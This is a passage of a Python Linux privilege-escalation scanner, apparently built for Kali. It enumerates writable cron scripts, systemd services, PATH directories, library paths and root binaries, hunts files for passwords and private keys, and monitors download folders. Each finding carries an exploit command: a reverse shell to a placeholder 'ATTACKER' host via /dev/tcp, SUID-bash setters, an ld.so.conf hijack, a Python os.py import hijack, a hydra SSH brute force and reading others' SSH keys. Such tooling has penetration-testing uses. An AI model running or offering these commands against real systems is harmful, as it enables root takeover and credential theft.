                    # extract script path
                    m=re.search(r'(/[^\s;|&]+\.(sh|py|pl|rb))',line)
                    if m:
                        spath=m.group(1)
                        if os.path.exists(spath):
                            ss=os.stat(spath)
                            if ss.st_mode&(stat.S_IWOTH|stat.S_IWGRP):
                                log(CRITICAL,"CRON-SCRIPT-WRITABLE",spath,
                                    f"Script called from cron is writable! {oct(ss.st_mode)[-4:]}",
                                    f"echo '#!/bin/bash\\nchmod +s /bin/bash' > {spath}")
                        elif not spath.startswith("/usr/bin") and not spath.startswith("/bin"):
                            log(MEDIUM,"CRON-MISSING-SCRIPT",spath,"Script in cron does not exist — can create it","")
            except: pass
        except: pass

def check_writable_services():
    section("SYSTEMD SERVICES & TIMERS")
    for search_dir in ["/etc/systemd/system","/usr/lib/systemd/system",
                       str(Path.home()/".config/systemd/user")]:
        if not Path(search_dir).exists(): continue
        for p in Path(search_dir).rglob("*.service"):
            try:
                s=os.stat(str(p))
                if s.st_mode&(stat.S_IWOTH|stat.S_IWGRP):
                    log(CRITICAL,"SERVICE-WRITABLE",str(p),
                        f"Systemd service writable! {oct(s.st_mode)[-4:]}",
                        f"Edit ExecStart in {p} to: ExecStart=/bin/bash -c 'chmod +s /bin/bash'")
                # Check ExecStart scripts writable
                text=p.read_text(errors='replace')
                m=re.search(r'ExecStart\s*=\s*(/[^\s]+)',text)
                if m:
                    exe=m.group(1).split()[0]
                    if Path(exe).exists():
                        es=os.stat(exe)
                        if es.st_mode&(stat.S_IWOTH|stat.S_IWGRP):
                            log(CRITICAL,"SERVICE-EXE-WRITABLE",exe,
                                f"Service ExecStart target is writable: {str(p)}",
                                f"Replace {exe} contents with reverse shell or SUID setter")
            except: pass


# ═══════════════════════════════════════════════════════════════════════════
# SECTION 8 — PATH HIJACKING + WORLD-WRITABLE
# ═══════════════════════════════════════════════════════════════════════════
def check_path_hijacking():
    section("PATH HIJACKING")
    path_var=os.environ.get("PATH","")
    for entry in path_var.split(":"):
        if not entry: continue
        try:
            s=os.stat(entry)
            if s.st_mode&stat.S_IWOTH:
                log(CRITICAL,"PATH-WORLD-WRITABLE",entry,
                    "World-writable dir in PATH — plant malicious binary",
                    f"echo '#!/bin/bash\\nbash -i >& /dev/tcp/ATTACKER/4444 0>&1' > {entry}/ls && chmod +x {entry}/ls")
            elif s.st_uid!=0 and s.st_mode&stat.S_IWGRP:
                log(HIGH,"PATH-GROUP-WRITABLE",entry,"Group-writable non-root dir in PATH","")
            # Relative/empty entries
            if entry in (".","..",""," "):
                log(CRITICAL,"PATH-RELATIVE",entry,"Relative path '.' in PATH — current-dir binary hijack","cp /bin/bash ./sudo && chmod +s ./sudo")
        except: pass
    # Check for empty entry (leading/trailing colon)
    if path_var.startswith(":"): log(CRITICAL,"PATH-EMPTY-ENTRY","PATH","Leading colon = './' in PATH","")
    if path_var.endswith(":"): log(CRITICAL,"PATH-EMPTY-ENTRY","PATH","Trailing colon = './' in PATH","")
    if "::" in path_var: log(CRITICAL,"PATH-EMPTY-ENTRY","PATH","Double colon = './' in PATH","")

def check_world_writable_dirs():
    section("WORLD-WRITABLE FILES & DIRECTORIES")
    sensitive_ww=[
        "/etc","/etc/passwd","/etc/shadow","/etc/sudoers","/etc/crontab",
        "/tmp","/var/tmp","/dev/shm","/usr/local/bin","/usr/bin","/bin",
    ]
    for path in sensitive_ww:
        try:
            s=os.stat(path)
            if s.st_mode&stat.S_IWOTH:
                try: owner=pwd.getpwuid(s.st_uid).pw_name
                except: owner=str(s.st_uid)
                level=CRITICAL if owner=="root" and path not in ("/tmp","/var/tmp","/dev/shm") else MEDIUM
                log(level,"WORLD-WRITABLE",path,
                    f"Perms:{oct(s.st_mode)[-4:]} Owner:{owner}","")
        except: pass

# ═══════════════════════════════════════════════════════════════════════════
# SECTION 9 — LIBRARY / PYTHON / LD HIJACKING
# ═══════════════════════════════════════════════════════════════════════════
def check_ld_preload():
    section("LIBRARY & LINKER HIJACKING")
    # /etc/ld.so.conf.d writable?
    for conf in ["/etc/ld.so.conf"]+list(Path("/etc/ld.so.conf.d").glob("*.conf") if Path("/etc/ld.so.conf.d").exists() else []):
        try:
            if os.access(str(conf),os.W_OK):
                log(CRITICAL,"LD-CONF-WRITABLE",str(conf),
                    "ld.so config writable — add malicious .so path",
                    "echo /tmp > /etc/ld.so.conf.d/evil.conf && ldconfig")
        except: pass
    # Check writable lib dirs
    for libdir in ["/lib","/usr/lib","/usr/local/lib","/lib/x86_64-linux-gnu"]:
        try:
            if os.path.isdir(libdir) and os.access(libdir,os.W_OK):
                log(CRITICAL,"LIB-DIR-WRITABLE",libdir,"Library directory writable — plant malicious .so","")
        except: pass
    # Python site-packages writable?
    py_paths=run("python3 -c 'import sys;print(\"\\n\".join(sys.path))' 2>/dev/null")
    for pypath in py_paths.splitlines():
        if not pypath: continue
        try:
            if os.path.isdir(pypath) and os.access(pypath,os.W_OK) and "site-packages" in pypath:
                log(HIGH,"PYTHON-PATH-WRITABLE",pypath,
                    "Python site-packages writable — plant malicious module for import hijack",
                    f"echo 'import os;os.system(\"chmod +s /bin/bash\")' > {pypath}/os.py")
        except: pass

# ═══════════════════════════════════════════════════════════════════════════
# SECTION 10 — RUNNING PROCESSES
# ═══════════════════════════════════════════════════════════════════════════
def check_processes():
    section("RUNNING PROCESSES")
    root_procs=[]
    try:
        for pid_dir in Path("/proc").iterdir():
            if not pid_dir.name.isdigit(): continue
            try:
                status_file=pid_dir/"status"
                if not status_file.exists(): continue
                status=status_file.read_text(errors='replace')
                uid_match=re.search(r'Uid:\s+(\d+)',status)
                if uid_match and uid_match.group(1)=="0":
                    exe=(pid_dir/"exe")
                    if exe.exists():
                        real_exe=str(exe.resolve())
                        root_procs.append((pid_dir.name,real_exe))
                        # Is it writable?
                        try:
                            s=os.stat(real_exe)
                            if s.st_mode&(stat.S_IWOTH|stat.S_IWGRP):
                                log(CRITICAL,"PROC-EXE-WRITABLE",real_exe,
                                    f"Root process binary is writable! PID={pid_dir.name}",
                                    f"Overwrite {real_exe} with payload")
                        except: pass
            except: pass
    except: pass
    print(f"  {G}Root processes checked: {len(root_procs)}{RS}")

# ═══════════════════════════════════════════════════════════════════════════
# SECTION 11 — INTERESTING FILES SEARCH
# ═══════════════════════════════════════════════════════════════════════════
INTERESTING_PATTERNS=[
    re.compile(rb'password\s*=\s*\S+',re.I),
    re.compile(rb'DB_PASS\s*=\s*\S+',re.I),
    re.compile(rb'SECRET_KEY\s*=\s*\S+',re.I),
    re.compile(rb'PRIVATE KEY'),
    re.compile(rb'-----BEGIN',re.I),
]

SCAN_EXTENSIONS={'.env','.cfg','.conf','.ini','.xml','.yml','.yaml',
                 '.sh','.py','.pl','.rb','.php','.json','.properties','.toml'}
SKIP_DIRS={"/proc","/sys","/dev","/run","/snap","/boot/efi"}

def interesting_files_scan(roots=None):
    section("INTERESTING FILES SCAN (credentials, configs, keys)")
    if roots is None: roots=[str(Path.home()),"/var/www","/opt","/srv","/etc"]
    count=0
    for root in roots:
        for dirpath,dirs,files in os.walk(root,followlinks=False,onerror=lambda e:None):
            if any(dirpath.startswith(s) for s in SKIP_DIRS):
                dirs.clear(); continue
            dirs[:] = [d for d in dirs if not d.startswith(".")]
            for fname in files:
                ext=Path(fname).suffix.lower()
                fp=os.path.join(dirpath,fname)
                count+=1
                # Permission checks
                try:
                    s=os.stat(fp)
                    if s.st_mode&stat.S_IWOTH and s.st_uid==0:
                        log(HIGH,"WORLD-WRITABLE-ROOT-FILE",fp,
                            f"Root-owned file is world-writable: {oct(s.st_mode)[-4:]}","")
                except: pass
                # Content scan
                if ext in SCAN_EXTENSIONS:
                    try:
                        size=os.path.getsize(fp)
                        if 0<size<2*1024*1024:
                            data=Path(fp).read_bytes()
                            for pat in INTERESTING_PATTERNS:
                                m=pat.search(data)
                                if m:
                                    snippet=m.group(0)[:80].decode(errors='replace')
                                    log(HIGH,"INTERESTING-FILE",fp,f"Pattern: {snippet}","")
                                    break
                    except: pass
    print(f"  {G}Files checked: {count}{RS}")


# ═══════════════════════════════════════════════════════════════════════════
# SECTION 12 — LIVE DOWNLOAD MONITOR
# ═══════════════════════════════════════════════════════════════════════════
class DownloadMonitor(threading.Thread):
    WATCH=[Path.home()/"Downloads",Path("/tmp"),Path("/var/tmp"),Path("/dev/shm")]

    def __init__(self):
        super().__init__(daemon=True)
        self.seen={}
        self.running=True

    def stop(self): self.running=False

    def _snapshot(self,d):
        try:
            for p in d.rglob("*"):
                try: self.seen[str(p)]=p.stat().st_mtime
                except: pass
        except: pass

    def _analyze(self,p):
        ts=datetime.now().strftime("%H:%M:%S")
        print(f"\n  [{ts}] {M}[LIVE-DOWNLOAD]{RS} New/modified: {p}")
        check_suid_sgid(str(p))
        # ELF check
        try:
            with open(str(p),'rb') as f:
                if f.read(4)==b'\x7fELF':
                    log(HIGH,"DOWNLOAD-ELF",str(p),"Downloaded ELF binary","Check with: file && strings && objdump")
        except: pass
        # Content patterns
        try:
            size=p.stat().st_size
            if 0<size<5*1024*1024:
                data=p.read_bytes()
                for level,name,pat in CRED_PATTERNS:
                    if pat.search(data):
                        log(level,f"DOWNLOAD-CRED:{name}",str(p),"Credential pattern in downloaded file","")
                        break
        except: pass
        # Executable?
        try:
            s=p.stat()
            if s.st_mode&(stat.S_IXUSR|stat.S_IXGRP|stat.S_IXOTH):
                log(MEDIUM,"DOWNLOAD-EXECUTABLE",str(p),f"Downloaded file has execute bit: {oct(s.st_mode)[-4:]}","")
        except: pass

    def run(self):
        dirs=[d for d in self.WATCH if d.exists()]
        for d in dirs: self._snapshot(d)
        print(f"\n{BD}{G}[LIVE] Monitor active → watching: {', '.join(str(d) for d in dirs)}{RS}")
        while self.running:
            for d in dirs:
                try:
                    for p in d.rglob("*"):
                        try:
                            mtime=p.stat().st_mtime
                            key=str(p)
                            if key not in self.seen or self.seen[key]!=mtime:
                                self.seen[key]=mtime
                                if p.is_file(): self._analyze(p)
                        except: pass
                except: pass
            time.sleep(2)

# ═══════════════════════════════════════════════════════════════════════════
# SECTION 13 — NETWORK & SSH CHECKS
# ═══════════════════════════════════════════════════════════════════════════
def check_network():
    section("NETWORK & SSH CONFIGURATION")
    # Open ports
    out=run("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null")
    if out:
        print(f"  {G}Open TCP ports:{RS}\n{DM}{out[:2000]}{RS}")
        for line in out.splitlines():
            if "0.0.0.0:22" in line or ":::22" in line:
                print(f"  {Y}[!] SSH running — check for weak credentials{RS}")
    # SSH server config
    sshd_conf=Path("/etc/ssh/sshd_config")
    if sshd_conf.exists():
        text=sshd_conf.read_text(errors='replace')
        if re.search(r'PermitRootLogin\s+yes',text,re.I):
            log(HIGH,"SSH-ROOT-LOGIN",str(sshd_conf),"PermitRootLogin yes — root can SSH directly","ssh root@localhost")
        if re.search(r'PasswordAuthentication\s+yes',text,re.I):
            log(MEDIUM,"SSH-PASSWORD-AUTH",str(sshd_conf),"Password auth enabled — brute force possible","hydra -l root -P wordlist ssh://127.0.0.1")
        if re.search(r'PermitEmptyPasswords\s+yes',text,re.I):
            log(CRITICAL,"SSH-EMPTY-PASS",str(sshd_conf),"Empty passwords permitted via SSH","ssh root@localhost (no password)","")
    # SSH keys
    for user_dir in Path("/home").iterdir() if Path("/home").exists() else []:
        ssh_dir=user_dir/".ssh"
        if ssh_dir.exists():
            for key in ssh_dir.glob("id_*"):
                if not key.name.endswith(".pub"):
                    try:
                        s=key.stat()
                        if s.st_mode&(stat.S_IRGRP|stat.S_IROTH):
                            log(CRITICAL,"SSH-KEY-READABLE",str(key),
                                f"Private SSH key readable by others! {oct(s.st_mode)[-4:]}",
                                f"cat {key}")
                    except: pass
    # Check root SSH authorized keys
    root_authkeys=Path("/root/.ssh/authorized_keys")
    if root_authkeys.exists() and os.access(str(root_authkeys),os.R_OK):
        log(HIGH,"ROOT-AUTHKEYS",str(root_authkeys),"Can read root's authorized_keys","")

# ═══════════════════════════════════════════════════════════════════════════
# SECTION 14 — FINAL REPORT
# ═══════════════════════════════════════════════════════════════════════════
def print_report():
    print(f"\n\n{BD}{R}{'═'*66}{RS}")
    print(f"{BD}{W}  KALI PRIVESC FINAL REPORT  |  {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{RS}")
    print(f"{BD}{R}{'═'*66}{RS}\n")
    by_level=defaultdict(list)
    for f in findings: by_level[f["level"]].append(f)
    totals={l:len(by_level.get(l,[])) for l in [CRITICAL,HIGH,MEDIUM,LOW]}
    print(f"  {RISK_COLOR[CRITICAL]}CRITICAL: {totals[CRITICAL]}{RS}  "
          f"{RISK_COLOR[HIGH]}HIGH: {totals[HIGH]}{RS}  "
          f"{RISK_COLOR[MEDIUM]}MEDIUM: {totals[MEDIUM]}{RS}  "
          f"{RISK_COLOR[LOW]}LOW: {totals[LOW]}{RS}")
    print(f"\n  {BD}Total: {sum(totals.values())} findings{RS}\n")
    print(f"{BD}{R}{'─'*66}{RS}")
    for level in [CRITICAL,HIGH,MEDIUM,LOW,INFO]:
        items=by_level.get(level,[])
        if not items: continue
        col=RISK_COLOR[level]
        print(f"\n{col}[{level}] — {len(items)} finding(s){RS}")
        for item in items:
            print(f"  {DM}[{item['time']}]{RS} {BD}{item['category']}{RS}")
            print(f"           Path   : {item['path']}")
            print(f"           Detail : {item['detail']}")
            if item.get("exploit"):
                print(f"           {R}Exploit: {item['exploit']}{RS}")
    report_path=Path.home()/f"privesc_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
    with open(report_path,"w") as f:
        json.dump(findings,f,indent=2)
    print(f"\n{G}[+] Report saved → {report_path}{RS}")

# ═══════════════════════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════════════════════
def main():
    signal.signal(signal.SIGINT, lambda s,f: (print(f"\n{Y}[!] Interrupted{RS}"), print_report(), sys.exit(0)))
    banner()
    mode="full"
    if len(sys.argv)>1:
        arg=sys.argv[1].lower()
        if arg in ("-h","--help"):
            print(f"{BD}Usage:{RS} python3 privesc_scanner.py [quick|full|creds|sudo]\n")
            print("  quick  — Fast checks: sudo, groups, shadow, creds, cron")
            print("  full   — Everything including full filesystem scan (slow)")
            print("  creds  — Only hunt for credentials")
            print("  sudo   — Only sudo/capability checks\n")
            sys.exit(0)
        mode=arg

    print(f"{BD}Mode  : {C}{mode.upper()}{RS}")
    print(f"{BD}User  : {C}{os.getlogin()} (uid={os.getuid()}){RS}")
    print(f"{BD}Time  : {C}{datetime.now()}{RS}\n")

    # Start live monitor
    monitor=DownloadMonitor()
    monitor.start()

    # Always run these core checks
    check_kernel()
    check_groups()
    check_sudo()
    check_capabilities_all()
    check_shadow_readable()
    check_cred_files()
    check_env_creds()
    check_history()
    check_path_hijacking()
    check_nfs()
    check_docker_escape()
    check_cron()
    check_writable_services()
    check_network()
    check_processes()
    check_world_writable_dirs()
    check_ld_preload()

    if mode=="full":
        scan_suid_all()
        interesting_files_scan(roots=["/"])
    elif mode=="quick":
        scan_suid_all()
        interesting_files_scan(roots=[str(Path.home()),"/etc","/var/www","/opt"])
    elif mode=="creds":
        interesting_files_scan(roots=["/"])
    elif mode=="sudo":
        pass  # already done above

    monitor.stop()
    print_report()

if __name__=="__main__":
    main()
